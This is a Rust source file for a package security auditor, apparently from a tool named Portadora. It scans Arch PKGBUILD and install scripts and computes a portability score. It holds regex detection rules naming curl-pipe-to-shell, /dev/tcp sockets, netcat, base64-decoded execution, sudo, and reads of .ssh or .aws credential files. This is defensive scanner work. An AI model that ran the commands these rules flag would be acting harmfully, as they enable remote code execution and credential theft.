//! Deterministic Security Engine & Portability Score Evaluator for Portadora.
//!
//! HARD INVARIANT: AI Motion has ZERO authority over this module. Any `Critical` finding
//! forces `AuditVerdict::Rejected` regardless of numeric Portability Score (0..=100).

use crate::ir::{
    validate_pkg_name, AppPermissionManifest, AuditVerdict, BuildSystem, ChecksumKind,
    DependencyResolution, ElfBinaryReport, InstallStrategy, PackageIr, PortabilityBreakdown,
    PortabilityReport, SecurityAudit, SecurityFinding, Severity, StageStatus,
};
use chrono::Utc;
use regex::Regex;
use std::collections::HashSet;
use std::sync::OnceLock;

struct StaticRule {
    code: &'static str,
    severity: Severity,
    category: &'static str,
    pattern: &'static str,
    message: &'static str,
}

const STATIC_RULES: &[StaticRule] = &[
    StaticRule {
        code: "EXEC_CURL_PIPE_SHELL",
        severity: Severity::Critical,
        category: "remote_code_execution",
        pattern: r"(?i)\b(?:curl|wget)\b[^\n|]*\|\s*(?:(?:/[^\s]+/)?sudo\s+)?(?:/[^\s]+/)?(?:ba|z|da|a)?sh\b",
        message: "Remote download piped directly into shell execution (curl/wget | sh)",
    },
    StaticRule {
        code: "EXEC_BASE64_PIPE_SHELL",
        severity: Severity::Critical,
        category: "obfuscated_payload",
        pattern: r"(?i)\bbase64\b[^\n|]*(-d|--decode)[^\n|]*\|\s*(?:ba|z|da|a)?sh\b",
        message: "Base64-decoded payload piped into shell",
    },
    StaticRule {
        code: "EXEC_DEV_TCP",
        severity: Severity::Critical,
        category: "network_backdoor",
        pattern: r"/dev/(?:tcp|udp)/",
        message: "Bash raw socket access (/dev/tcp or /dev/udp)",
    },
    StaticRule {
        code: "EXEC_EVAL",
        severity: Severity::Critical,
        category: "obfuscated_payload",
        pattern: r"(?:^|[;&|{}\s(])eval\s+",
        message: "Dynamic shell eval() detected inside PKGBUILD",
    },
    StaticRule {
        code: "EXEC_ANSI_C_HEX_OBFUSCATION",
        severity: Severity::Critical,
        category: "obfuscated_payload",
        pattern: r"(?:\$'(?:\\.|[^'\\])*\\(?:x[0-9a-fA-F]{1,2}|[0-7]{2,3}|u[0-9a-fA-F]{1,4}|U[0-9a-fA-F]{1,8})|\bprintf\b[^\n]*\\(?:x[0-9a-fA-F]{1,2}|[0-7]{2,3}|u[0-9a-fA-F]{1,4}|U[0-9a-fA-F]{1,8}))",
        message: "Hex/octal/unicode string obfuscation ($'\\x..' / printf escape) detected",
    },
    StaticRule {
        code: "EXEC_BASH_HERESTRING",
        severity: Severity::Critical,
        category: "obfuscated_payload",
        pattern: r"(?i)(?:/[^\s]+/)?\b(?:ba|z|da)?sh(?:\s+[^\n<]*)?\s*<<<",
        message: "Shell execution via here-string (sh <<<) detected",
    },
    StaticRule {
        code: "EXEC_INLINE_INTERPRETER_NET",
        severity: Severity::Critical,
        category: "remote_code_execution",
        pattern: r"(?i)\b(?:nc|ncat|netcat|socat)\b|(?:/[^\s]+/)?\b(?:python3?|perl|ruby)\s+(?:-[A-Za-z]+\s+)*(?:-[ce]\s*[^\n]*(?:urllib|requests|socket|http|exec|eval|base64|os\.system|subprocess)|<<)",
        message: "Suspicious inline interpreter/netcat network, heredoc, or obfuscated execution",
    },
    StaticRule {
        code: "PRIV_ESCALATION",
        severity: Severity::Critical,
        category: "privilege_escalation",
        pattern: r"(?:^|[;&|(\s])(?:/[^\s]+/)?(?:sudo|pkexec|doas)\s+|(?:/[^\s]+/)?\bsu\s+-?c\b",
        message: "Privilege escalation command (sudo/su/pkexec/doas) inside build/install recipe",
    },
    StaticRule {
        code: "SENSITIVE_VAULT_ACCESS",
        severity: Severity::Critical,
        category: "secret_exfiltration",
        pattern: r#"(?i)(?:^|[\s/"'~=:{}])(?:\.ssh|\.gnupg|\.blaze-signing|blazeai_secrets\.json|\.aws/credentials|\.kube/config)"#,
        message: "Access to user secret vaults (.ssh, .gnupg, .blaze-signing, credentials)",
    },
    StaticRule {
        code: "HOST_SYSTEM_MUTATION",
        severity: Severity::Critical,
        category: "host_tampering",
        pattern: r"(?:(?:>|>>)\s*(?:/(?:etc|boot|usr|opt|var|home)/|~/|\$HOME/)|\b(?:cp|mv|rm|chmod|chown|tee|install)\b[^\n]*\s+(?:/(?:etc|boot|usr/lib/systemd|var/lib/blaze)/|~/|\$HOME/))",
        message: "Direct write/mutation targeting host /etc, /boot, /usr, /opt, /var, or /home outside $pkgdir",
    },
    StaticRule {
        code: "DYNAMIC_CMD_SUBST_IN_HEADER",
        severity: Severity::High,
        category: "dynamic_expansion",
        pattern: r"^\s*(?:pkgname|pkgbase|source(?:_x86_64)?|depends(?:_x86_64)?)\s*\+?=\s*[^\n]*(?:\$\(|`)",
        message: "Command substitution ($(...) or backticks) inside top-level package header variable",
    },
    StaticRule {
        code: "RAW_NETWORK_IN_BUILD",
        severity: Severity::High,
        category: "unverified_network",
        pattern: r"(?i)\b(?:curl|wget|git\s+clone|pip\s+install|npm\s+install|go\s+get)\b",
        message: "Network download tool invoked inside PKGBUILD script (blocked under --network=none build)",
    },
    StaticRule {
        code: "BACKGROUND_DAEMON_SPAWN",
        severity: Severity::High,
        category: "persistence",
        pattern: r"(?i)\b(?:nohup|setsid|disown|systemctl\s+enable|crontab)\b",
        message: "Background daemon/persistence mechanism inside recipe",
    },
];

fn compiled_static_rules() -> &'static [(&'static StaticRule, Regex)] {
    static RULES: OnceLock<Vec<(&'static StaticRule, Regex)>> = OnceLock::new();
    RULES.get_or_init(|| {
        STATIC_RULES
            .iter()
            .map(|r| (r, Regex::new(r.pattern).expect("valid static security regex")))
            .collect()
    })
}

fn pure_meta_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r#"^(?:pkgdesc|url)=(?:'[^']*'|"[^"\\$`]*"|[A-Za-z0-9._:/@+-]+)$"#)
            .expect("valid pure metadata regex")
    })
}

fn multiline_obfuscation_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r#"(?s)(?:\$'(?:\\.|[^'\\])*\\(?:x[0-9a-fA-F]{1,2}|[0-7]{2,3}|u[0-9a-fA-F]{1,4}|U[0-9a-fA-F]{1,8})|\bprintf\b(?:[^\n;&|'"]|'[^']*'|"[^"\\]*(?:\\.[^"\\]*)*")*(?:'[^']*\\(?:x[0-9a-fA-F]{1,2}|[0-7]{2,3}|u[0-9a-fA-F]{1,4}|U[0-9a-fA-F]{1,8})|"(?:\\\\|\\"|\\[^"\\]|[^"\\])*\\+(?:x[0-9a-fA-F]{1,2}|[0-7]{2,3}|u[0-9a-fA-F]{1,4}|U[0-9a-fA-F]{1,8})|\\+(?:x[0-9a-fA-F]{1,2}|[0-7]{2,3}|u[0-9a-fA-F]{1,4}|U[0-9a-fA-F]{1,8})))"#,
        )
        .expect("valid multiline obfuscation regex")
    })
}

fn is_allowed_remote_scheme(uri: &str) -> bool {
    let lower = uri.to_ascii_lowercase();
    lower.starts_with("https://")
        || lower.starts_with("git+https://")
        || !uri.contains("://") // local file inside AUR snapshot dir
}

fn is_insecure_scheme(uri: &str) -> bool {
    let lower = uri.to_ascii_lowercase();
    lower.starts_with("http://")
        || lower.starts_with("git://")
        || lower.starts_with("git+http://")
        || lower.starts_with("ftp://")
}

/// Runs deterministic static security & integrity checks on `PackageIr` + raw `PKGBUILD` + `.install`.
pub fn run_security_audit(
    ir: &PackageIr,
    pkgbuild: Option<&str>,
    install_script_body: Option<&str>,
) -> SecurityAudit {
    let mut findings = Vec::new();

    if let Err(err) = validate_pkg_name(&ir.pkgname) {
        findings.push(SecurityFinding {
            code: "UNSAFE_PACKAGE_NAME".to_string(),
            severity: Severity::Critical,
            category: "path_traversal".to_string(),
            message: format!("Unsafe package identifier rejected: {err}"),
            line: None,
            evidence: Some(ir.pkgname.chars().take(120).collect()),
        });
    }

    if let Err(err) = ir.validate_version_fields() {
        findings.push(SecurityFinding {
            code: "UNSAFE_VERSION_STRING".to_string(),
            severity: Severity::Critical,
            category: "path_traversal".to_string(),
            message: format!("Unsafe package version rejected (path traversal / metacharacter guard): {err}"),
            line: None,
            evidence: Some(ir.full_version().chars().take(120).collect()),
        });
    }

    if !ir.pkgbuild_present {
        findings.push(SecurityFinding {
            code: "MISSING_PKGBUILD".to_string(),
            severity: Severity::Critical,
            category: "integrity".to_string(),
            message: "PKGBUILD is missing; cannot verify build commands".to_string(),
            line: None,
            evidence: None,
        });
    }

    if !ir.srcinfo_present {
        findings.push(SecurityFinding {
            code: "MISSING_SRCINFO".to_string(),
            severity: Severity::Warn,
            category: "metadata".to_string(),
            message: ".SRCINFO missing; parsed statically from PKGBUILD only".to_string(),
            line: None,
            evidence: None,
        });
    }

    // 1. .SRCINFO <-> PKGBUILD parity drift (confirmed mismatch -> Critical / Rejected)
    for drift in &ir.drift_notes {
        findings.push(SecurityFinding {
            code: "SRCINFO_PKGBUILD_DRIFT".to_string(),
            severity: Severity::Critical,
            category: "integrity".to_string(),
            message: format!(".SRCINFO / PKGBUILD mismatch: {drift}"),
            line: None,
            evidence: Some(drift.clone()),
        });
    }

    // 1b. Unsupported dynamic Bash expressions (separated cleanly -> High / NeedsReview, NOT false drift)
    for dyn_note in &ir.dynamic_notes {
        findings.push(SecurityFinding {
            code: "DYNAMIC_PKGBUILD_EXPRESSION".to_string(),
            severity: Severity::High,
            category: "dynamic_expansion".to_string(),
            message: format!("Unsupported dynamic PKGBUILD expression requires review: {dyn_note}"),
            line: None,
            evidence: Some(dyn_note.clone()),
        });
    }

    // 2. Source URL schemes & checksums
    if ir.sources.is_empty() {
        findings.push(SecurityFinding {
            code: "NO_SOURCES".to_string(),
            severity: Severity::Warn,
            category: "source_integrity".to_string(),
            message: "No source entries declared (meta-package or dynamic fetch)".to_string(),
            line: None,
            evidence: None,
        });
    }

    for src in &ir.sources {
        let is_git = src.uri.to_ascii_lowercase().starts_with("git+");
        if is_insecure_scheme(&src.uri) {
            findings.push(SecurityFinding {
                code: "INSECURE_SOURCE_SCHEME".to_string(),
                severity: Severity::Critical,
                category: "source_integrity".to_string(),
                message: format!("Unencrypted/insecure source URL scheme rejected: {}", src.uri),
                line: None,
                evidence: Some(src.uri.clone()),
            });
        } else if !is_allowed_remote_scheme(&src.uri) {
            findings.push(SecurityFinding {
                code: "UNSUPPORTED_SOURCE_SCHEME".to_string(),
                severity: Severity::High,
                category: "source_integrity".to_string(),
                message: format!("Disallowed source URL scheme: {}", src.uri),
                line: None,
                evidence: Some(src.uri.clone()),
            });
        }

        match src.checksum_kind {
            ChecksumKind::Sha256 | ChecksumKind::Sha512 | ChecksumKind::Blake2b => {}
            ChecksumKind::Sha1 | ChecksumKind::Md5 => {
                findings.push(SecurityFinding {
                    code: "WEAK_CHECKSUM".to_string(),
                    severity: Severity::High,
                    category: "source_integrity".to_string(),
                    message: format!(
                        "Weak checksum algorithm ({:?}) for source '{}'; upgrade to SHA-256/512",
                        src.checksum_kind, src.uri
                    ),
                    line: None,
                    evidence: Some(src.uri.clone()),
                });
            }
            ChecksumKind::Skip => {
                // git+https:// pinned to a tag/commit often uses SKIP; still requires review,
                // while SKIP on an HTTPS tarball/binary is Critical!
                let sev = if is_git && (src.uri.contains("#commit=") || src.uri.contains("#tag=")) {
                    Severity::Warn
                } else if is_git {
                    Severity::High
                } else {
                    Severity::Critical
                };
                findings.push(SecurityFinding {
                    code: "CHECKSUM_SKIPPED".to_string(),
                    severity: sev,
                    category: "source_integrity".to_string(),
                    message: format!("Checksum verification skipped ('SKIP') for '{}'", src.uri),
                    line: None,
                    evidence: Some(src.uri.clone()),
                });
            }
            ChecksumKind::Missing => {
                findings.push(SecurityFinding {
                    code: "CHECKSUM_MISSING".to_string(),
                    severity: Severity::Critical,
                    category: "source_integrity".to_string(),
                    message: format!("Missing checksum for source '{}'", src.uri),
                    line: None,
                    evidence: Some(src.uri.clone()),
                });
            }
        }
    }

    // 3. Static PKGBUILD analysis
    //    - Scans full POSIX backslash-joined logical lines (zero-space `\`+newline removal)
    //    - Scans fresh continuation chains after any `#...\` line (prevents `#note\` gluing onto `base64`/`cp`/`curl`/etc.)
    //    - Never strips inline `#` comments (eliminates multi-line quote / nested subshell / `case` desync)
    //    - Runs a whole-file multiline `$'...'` & `printf` escape pass (catches literal newlines inside quotes)
    if let Some(pb) = pkgbuild {
        let compiled = compiled_static_rules();
        let pure_meta_re = pure_meta_regex();
        let mut seen_hits: HashSet<(&'static str, usize)> = HashSet::new();
        let (logical_lines, pure_meta_lines) = collect_logical_lines_for_audit(pb, Some(pure_meta_re));

        for (line_no, logical_line, from_hash_restart) in logical_lines {
            let trimmed = logical_line.trim();
            if trimmed.is_empty() || trimmed.starts_with('#') {
                continue;
            }
            let is_pure_meta_assign =
                pure_meta_re.is_match(trimmed) || (from_hash_restart && pure_meta_lines.contains(&line_no));
            for (rule, re) in compiled {
                if rule.code == "RAW_NETWORK_IN_BUILD" && is_pure_meta_assign {
                    continue;
                }
                if re.is_match(trimmed) && seen_hits.insert((rule.code, line_no)) {
                    findings.push(SecurityFinding {
                        code: rule.code.to_string(),
                        severity: rule.severity,
                        category: rule.category.to_string(),
                        message: rule.message.to_string(),
                        line: Some(line_no),
                        evidence: Some(trimmed.chars().take(140).collect()),
                    });
                }
            }
        }

        // Whole-file multiline `$'...'` and `printf` hex/octal/unicode escape scan
        // (scans both raw text and POSIX-joined text without blanking `#` inside quotes)
        for (line_no, evidence) in scan_multiline_obfuscation(pb) {
            if seen_hits.insert(("EXEC_ANSI_C_HEX_OBFUSCATION", line_no)) {
                findings.push(SecurityFinding {
                    code: "EXEC_ANSI_C_HEX_OBFUSCATION".to_string(),
                    severity: Severity::Critical,
                    category: "obfuscated_payload".to_string(),
                    message: "Multiline hex/octal/unicode string obfuscation ($'\\x..' / printf escape) detected".to_string(),
                    line: Some(line_no),
                    evidence: Some(evidence),
                });
            }
        }
    }

    // 4. .install lifecycle scriptlet audit (covers base + all split-package scripts)
    if let Some(ref script_name) = ir.install_script {
        let all_scripts_label = if ir.install_scripts.len() > 1 {
            ir.install_scripts.join(", ")
        } else {
            script_name.clone()
        };
        findings.push(SecurityFinding {
            code: "AUR_INSTALL_SCRIPTLET".to_string(),
            severity: Severity::High,
            category: "lifecycle_hook".to_string(),
            message: format!(
                "Package ships Arch lifecycle hook '{all_scripts_label}' (never auto-executed on Fedora host)"
            ),
            line: None,
            evidence: Some(all_scripts_label.clone()),
        });
        if let Some(body) = install_script_body {
            let compiled = compiled_static_rules();
            let mut seen_hook_hits: HashSet<(&'static str, usize)> = HashSet::new();
            let mut active_script = script_name.as_str();
            let mut line_scripts: Vec<(usize, &str)> = Vec::new();
            for (idx, raw_line) in body.lines().enumerate() {
                if let Some(rest) = raw_line.strip_prefix("# --- ") {
                    if let Some(fname) = rest.strip_suffix(" ---") {
                        active_script = fname;
                    }
                }
                line_scripts.push((idx + 1, active_script));
            }
            let script_for_line = |ln: usize| -> &str {
                line_scripts
                    .get(ln.saturating_sub(1))
                    .map(|(_, s)| *s)
                    .unwrap_or(script_name.as_str())
            };
            let (logical_lines, _) = collect_logical_lines_for_audit(body, None);
            for (line_no, logical_line, _) in logical_lines {
                let trimmed = logical_line.trim();
                if trimmed.is_empty() || trimmed.starts_with('#') {
                    continue;
                }
                let src_script = script_for_line(line_no);
                for (rule, re) in compiled {
                    if re.is_match(trimmed) && seen_hook_hits.insert((rule.code, line_no)) {
                        findings.push(SecurityFinding {
                            code: format!("INSTALL_HOOK_{}", rule.code),
                            severity: Severity::Critical,
                            category: "lifecycle_hook".to_string(),
                            message: format!("Dangerous command inside {src_script}: {}", rule.message),
                            line: Some(line_no),
                            evidence: Some(trimmed.chars().take(140).collect()),
                        });
                    }
                }
            }

            for (line_no, evidence) in scan_multiline_obfuscation(body) {
                if seen_hook_hits.insert(("EXEC_ANSI_C_HEX_OBFUSCATION", line_no)) {
                    let src_script = script_for_line(line_no);
                    findings.push(SecurityFinding {
                        code: "INSTALL_HOOK_EXEC_ANSI_C_HEX_OBFUSCATION".to_string(),
                        severity: Severity::Critical,
                        category: "lifecycle_hook".to_string(),
                        message: format!(
                            "Dangerous command inside {src_script}: Multiline hex/octal/unicode string obfuscation detected"
                        ),
                        line: Some(line_no),
                        evidence: Some(evidence),
                    });
                }
            }
        }
    }

    let critical_count = findings
        .iter()
        .filter(|f| f.severity == Severity::Critical)
        .count();
    let high_count = findings
        .iter()
        .filter(|f| f.severity == Severity::High)
        .count();
    let warn_count = findings
        .iter()
        .filter(|f| f.severity == Severity::Warn)
        .count();
    let info_count = findings
        .iter()
        .filter(|f| f.severity == Severity::Info)
        .count();

    SecurityAudit {
        findings,
        critical_count,
        high_count,
        warn_count,
        info_count,
        has_critical_veto: critical_count > 0,
    }
}

fn has_odd_trailing_backslashes(s: &str) -> bool {
    let count = s.bytes().rev().take_while(|&b| b == b'\\').count();
    count % 2 == 1
}

/// Joins a POSIX backslash-continuation chain starting at 0-based `start_idx` in `raw_lines`
/// (removing `\`+newline with ZERO injected space; standalone `#` comment lines never continue).
/// Returns `(joined_text, end_idx_inclusive)`.
fn join_posix_chain_from(raw_lines: &[&str], start_idx: usize) -> (String, usize) {
    let mut acc = String::new();
    let mut idx = start_idx;
    while idx < raw_lines.len() {
        let no_cr = raw_lines[idx].trim_end_matches('\r');
        let is_standalone_comment = no_cr.trim_start().starts_with('#');
        if !is_standalone_comment && has_odd_trailing_backslashes(no_cr) {
            if let Some(stripped) = no_cr.strip_suffix('\\') {
                acc.push_str(stripped);
            }
            idx += 1;
        } else {
            acc.push_str(no_cr);
            return (acc, idx);
        }
    }
    (acc, raw_lines.len().saturating_sub(1))
}

/// Returns `((line_no, logical_line, from_hash_restart), pure_meta_line_numbers)`.
///
/// 1. Pass 1: Standard POSIX zero-space continuation chains across the whole file.
///    If a chain matches `pure_meta_re` (a strict single-quoted/double-quoted `pkgdesc=` or
///    `url=` with NO quotes/backslashes/command substitutions inside), every raw line number
///    in that chain is recorded in `pure_meta_lines`.
/// 2. Pass 2: For every line `k` whose immediate predecessor `k - 1` contained `#` AND ended
///    in an odd number of `\` (potential inline comment ending in `\`), emit the full POSIX
///    continuation chain starting fresh at line `k` (so `#note\` can NEVER glue onto a
///    following `base64`/`cp`/`curl`/`python3`/`printf`/`depends` command even when line `k`
///    itself legitimately contains `#`).
///
/// Deduplication uses a `HashSet<(usize, String)>` ($O(N)$).
fn collect_logical_lines_for_audit(
    text: &str,
    pure_meta_re: Option<&Regex>,
) -> (Vec<(usize, String, bool)>, HashSet<usize>) {
    let raw_lines: Vec<&str> = text.lines().collect();
    let mut out: Vec<(usize, String, bool)> = Vec::with_capacity(raw_lines.len());
    let mut seen: HashSet<(usize, String)> = HashSet::with_capacity(raw_lines.len());
    let mut pure_meta_lines: HashSet<usize> = HashSet::new();

    // Pass 1: standard POSIX continuation walk
    let mut idx = 0usize;
    while idx < raw_lines.len() {
        let (joined, end_idx) = join_posix_chain_from(&raw_lines, idx);
        let line_no = idx + 1;
        if let Some(re) = pure_meta_re {
            if re.is_match(joined.trim()) {
                for l in line_no..=(end_idx + 1) {
                    pure_meta_lines.insert(l);
                }
            }
        }
        if seen.insert((line_no, joined.clone())) {
            out.push((line_no, joined, false));
        }
        idx = end_idx + 1;
    }

    // Pass 2: fresh POSIX chains starting after any non-comment-only line containing `#` + trailing `\`
    for k in 1..raw_lines.len() {
        let prev = raw_lines[k - 1].trim_end_matches('\r');
        if !prev.trim_start().starts_with('#')
            && prev.contains('#')
            && has_odd_trailing_backslashes(prev)
        {
            let (joined, end_idx) = join_posix_chain_from(&raw_lines, k);
            let line_no = k + 1;
            if let Some(re) = pure_meta_re {
                if re.is_match(joined.trim()) {
                    for l in line_no..=(end_idx + 1) {
                        pure_meta_lines.insert(l);
                    }
                }
            }
            if seen.insert((line_no, joined.clone())) {
                out.push((line_no, joined, true));
            }
        }
    }

    (out, pure_meta_lines)
}

/// Runs `multiline_obfuscation_regex()` over `buf` using `find_at` so a comment line with an
/// unclosed `$'` or `printf "` NEVER swallows subsequent non-comment lines (advances only past
/// the newline ending the comment line, never `m.end()`).
fn scan_buf_multiline_obfuscation(
    buf: &str,
    raw_lines: &[&str],
    line_starts: Option<&[usize]>,
    seen_lines: &mut HashSet<usize>,
    hits: &mut Vec<(usize, String)>,
) {
    let re = multiline_obfuscation_regex();
    let mut pos = 0usize;
    while pos < buf.len() {
        let Some(m) = re.find_at(buf, pos) else {
            break;
        };
        let doc_line_idx = buf[..m.start()].bytes().filter(|&b| b == b'\n').count();
        let line_no = match line_starts {
            Some(map) => map.get(doc_line_idx).copied().unwrap_or(doc_line_idx + 1),
            None => doc_line_idx + 1,
        };
        let starts_in_comment = raw_lines
            .get(line_no.saturating_sub(1))
            .is_some_and(|l| l.trim_start().starts_with('#'));
        if starts_in_comment {
            // Advance ONLY to the byte after the newline terminating this comment line!
            pos = match buf[m.start()..].find('\n') {
                Some(offset) => m.start() + offset + 1,
                None => buf.len(),
            };
            continue;
        }
        if seen_lines.insert(line_no) {
            hits.push((
                line_no,
                m.as_str().replace('\n', "\\n").chars().take(140).collect(),
            ));
        }
        pos = m.end().max(pos + 1);
    }
}

/// Scans raw text, standard POSIX backslash-joined text, and hash-restarted POSIX text for
/// multiline `$'...'` and `printf` hex/octal/unicode obfuscation without stripping `#` inside
/// multiline quotes or letting comment lines swallow subsequent payloads.
fn scan_multiline_obfuscation(text: &str) -> Vec<(usize, String)> {
    let raw_lines: Vec<&str> = text.lines().collect();
    let mut hits: Vec<(usize, String)> = Vec::new();
    let mut seen_lines: HashSet<usize> = HashSet::new();

    // Pass 1: raw text verbatim
    scan_buf_multiline_obfuscation(text, &raw_lines, None, &mut seen_lines, &mut hits);

    // Pass 2a: standard POSIX join across ALL non-standalone-`#` lines (catches `y="#"; x=$\` + `\n'\n\x63'` and `printf '#%s' \` + `\n'\n\x63'`)
    let mut joined_std = String::with_capacity(text.len());
    let mut std_starts: Vec<usize> = Vec::with_capacity(raw_lines.len());
    for (idx, raw) in raw_lines.iter().enumerate() {
        let no_cr = raw.trim_end_matches('\r');
        let line_no = idx + 1;
        if joined_std.is_empty() || joined_std.ends_with('\n') {
            std_starts.push(line_no);
        }
        if !no_cr.trim_start().starts_with('#') && has_odd_trailing_backslashes(no_cr) {
            if let Some(stripped) = no_cr.strip_suffix('\\') {
                joined_std.push_str(stripped);
            }
        } else {
            joined_std.push_str(no_cr);
            joined_std.push('\n');
        }
    }
    scan_buf_multiline_obfuscation(
        &joined_std,
        &raw_lines,
        Some(&std_starts),
        &mut seen_lines,
        &mut hits,
    );

    // Pass 2b: space-delimited `#...\` POSIX join (prevents `echo ok #note\` gluing onto
    // `printf '#%s' \` + `\n'\n\x63'` or `pr\`+`\nintf '\n\x63'` in O(N) linear time)
    if text.contains('#') {
        let mut joined_hash = String::with_capacity(text.len());
        let mut hash_starts: Vec<usize> = Vec::with_capacity(raw_lines.len());
        for (idx, raw) in raw_lines.iter().enumerate() {
            let no_cr = raw.trim_end_matches('\r');
            let line_no = idx + 1;
            if joined_hash.is_empty() || joined_hash.ends_with('\n') {
                hash_starts.push(line_no);
            }
            if !no_cr.trim_start().starts_with('#') && has_odd_trailing_backslashes(no_cr) {
                if let Some(stripped) = no_cr.strip_suffix('\\') {
                    joined_hash.push_str(stripped);
                    if no_cr.contains('#') {
                        joined_hash.push(' ');
                    }
                }
            } else {
                joined_hash.push_str(no_cr);
                joined_hash.push('\n');
            }
        }
        scan_buf_multiline_obfuscation(
            &joined_hash,
            &raw_lines,
            Some(&hash_starts),
            &mut seen_lines,
            &mut hits,
        );
    }

    hits
}

/// Computes the deterministic Portability Score (0..=100), 3-tier `AuditVerdict`, and recommended strategy.
///
/// INVARIANT: `security.has_critical_veto == true` ALWAYS yields `AuditVerdict::Rejected`
/// and `InstallStrategy::Unsupported` regardless of numeric score.
pub fn evaluate_portability(
    ir: &PackageIr,
    security: SecurityAudit,
    dependencies: Vec<DependencyResolution>,
    elf_reports: Vec<ElfBinaryReport>,
) -> PortabilityReport {
    // 1. Metadata score (max 20)
    let mut meta_pts: i32 = 20;
    let mut meta_status = StageStatus::Passed;
    if !ir.srcinfo_present {
        meta_pts -= 5;
        meta_status = StageStatus::Partial;
    }
    if ir.pkgver.is_empty() || ir.pkgdesc.is_empty() || ir.license.is_empty() {
        meta_pts -= 6;
        meta_status = StageStatus::Partial;
    }
    let supports_x86_64 = ir.arch.is_empty()
        || ir
            .arch
            .iter()
            .any(|a| a == "x86_64" || a == "any");
    if !supports_x86_64 {
        meta_pts = 0;
        meta_status = StageStatus::Failed;
    }

    // 2. Dependencies score (max 25) — evaluate required runtime & build deps (never penalize optional/check deps)
    let required_deps: Vec<&DependencyResolution> = dependencies
        .iter()
        .filter(|d| d.role == "runtime" || d.role == "build")
        .collect();
    let total_deps = required_deps.len();
    let unmapped_deps = required_deps
        .iter()
        .filter(|d| d.source == "unmapped")
        .count();
    let (dep_pts, dep_status) = if total_deps == 0 {
        (25, StageStatus::Passed)
    } else if unmapped_deps == 0 {
        (25, StageStatus::Passed)
    } else {
        let mapped_ratio = (total_deps - unmapped_deps) as f64 / total_deps as f64;
        let pts = (mapped_ratio * 25.0).round() as i32;
        let st = if mapped_ratio >= 0.6 {
            StageStatus::Partial
        } else {
            StageStatus::Failed
        };
        (pts, st)
    };

    // 3. Build instructions score (max 20)
    let (build_pts, build_status) = match ir.build_system {
        BuildSystem::PrebuiltBinary | BuildSystem::AppImage => (20, StageStatus::Passed),
        BuildSystem::Cargo
        | BuildSystem::Go
        | BuildSystem::CMake
        | BuildSystem::Meson
        | BuildSystem::PythonPep517 => (18, StageStatus::Passed),
        BuildSystem::MakeAutotools => (14, StageStatus::Partial),
        BuildSystem::ComplexBash => (9, StageStatus::Partial),
        BuildSystem::Unknown => (6, StageStatus::Partial),
    };

    // 4. Security audit score (max 25)
    let (sec_pts, sec_status) = if security.has_critical_veto {
        (0, StageStatus::Failed)
    } else if security.high_count > 0 {
        ((25 - (security.high_count as i32 * 8)).max(5), StageStatus::Partial)
    } else if security.warn_count > 0 {
        ((25 - (security.warn_count as i32 * 3)).max(15), StageStatus::Passed)
    } else {
        (25, StageStatus::Passed)
    };

    // 5. ELF/ABI discovery score (max 10)
    let (elf_pts, elf_status, elf_incompatible) = if elf_reports.is_empty() {
        (8, StageStatus::Skipped, false)
    } else if elf_reports.iter().all(|e| e.abi_compatible) {
        (10, StageStatus::Passed, false)
    } else {
        (3, StageStatus::Partial, true)
    };

    let raw_score = (meta_pts + dep_pts + build_pts + sec_pts + elf_pts).clamp(0, 100) as u8;

    let (verdict, recommended_strategy) = if security.has_critical_veto || !supports_x86_64 {
        (AuditVerdict::Rejected, InstallStrategy::Unsupported)
    } else if security.high_count > 0 {
        let strat = if ir.build_system.is_declarative_native_candidate() && !elf_incompatible {
            InstallStrategy::NativeIsolated
        } else {
            InstallStrategy::ArchOciSandbox
        };
        (AuditVerdict::NeedsReview, strat)
    } else if elf_incompatible
        || !ir.build_system.is_declarative_native_candidate()
        || unmapped_deps > 0
    {
        let verdict = if raw_score >= 65 {
            AuditVerdict::Portable
        } else {
            AuditVerdict::NeedsReview
        };
        (verdict, InstallStrategy::ArchOciSandbox)
    } else if raw_score >= 75 {
        (AuditVerdict::Portable, InstallStrategy::NativeIsolated)
    } else {
        (AuditVerdict::NeedsReview, InstallStrategy::NativeIsolated)
    };

    let compatibility_mode = recommended_strategy.compatibility_mode();
    let recommended_profile =
        AppPermissionManifest::infer_for_package(ir, false).application.profile;
    let dep_map_version = crate::deps::active_dependency_map_version();
    let generated_at = Utc::now().to_rfc3339();
    let audit_fingerprint = crate::ir::AuditFingerprint::build(
        ir,
        &dep_map_version,
        recommended_profile,
        verdict,
        raw_score,
        generated_at.clone(),
    );

    PortabilityReport {
        ir: ir.clone(),
        score: raw_score,
        verdict,
        recommended_strategy,
        compatibility_mode,
        recommended_profile,
        dep_map_version,
        audit_fingerprint,
        breakdown: PortabilityBreakdown {
            metadata: meta_status,
            dependencies: dep_status,
            build_instructions: build_status,
            security_audit: sec_status,
            elf_abi: elf_status,
        },
        security,
        dependencies,
        elf_reports,
        ai_note: None,
        generated_at,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::parser::parse_aur_recipe;

    const CLEAN_SRCINFO: &str = r#"
pkgbase = hello-bin
	pkgdesc = Clean static binary tool
	pkgver = 1.0.0
	pkgrel = 1
	url = https://example.org/hello
	arch = x86_64
	license = MIT
	depends = glibc
	source = https://example.org/hello-1.0.0.tar.gz
	sha256sums = e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855

pkgname = hello-bin
"#;

    const CLEAN_PKGBUILD: &str = r#"
pkgname=hello-bin
pkgver=1.0.0
pkgrel=1
pkgdesc="Clean static binary tool"
arch=('x86_64')
url="https://example.org/hello"
license=('MIT')
depends=('glibc')
source=('https://example.org/hello-1.0.0.tar.gz')
sha256sums=('e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855')

package() {
  install -Dm755 hello "$pkgdir/usr/bin/hello"
}
"#;

    #[test]
    fn clean_binary_package_scores_portable_native() {
        let ir = parse_aur_recipe(Some(CLEAN_SRCINFO), Some(CLEAN_PKGBUILD)).unwrap();
        let audit = run_security_audit(&ir, Some(CLEAN_PKGBUILD), None);
        assert!(!audit.has_critical_veto);
        assert_eq!(audit.critical_count, 0);
        let rep = evaluate_portability(&ir, audit, vec![], vec![]);
        assert_eq!(rep.verdict, AuditVerdict::Portable);
        assert_eq!(rep.recommended_strategy, InstallStrategy::NativeIsolated);
        assert!(rep.score >= 90, "score={}", rep.score);
    }

    #[test]
    fn malicious_pkgbuild_patterns_always_trigger_critical_rejected_veto() {
        let payloads = [
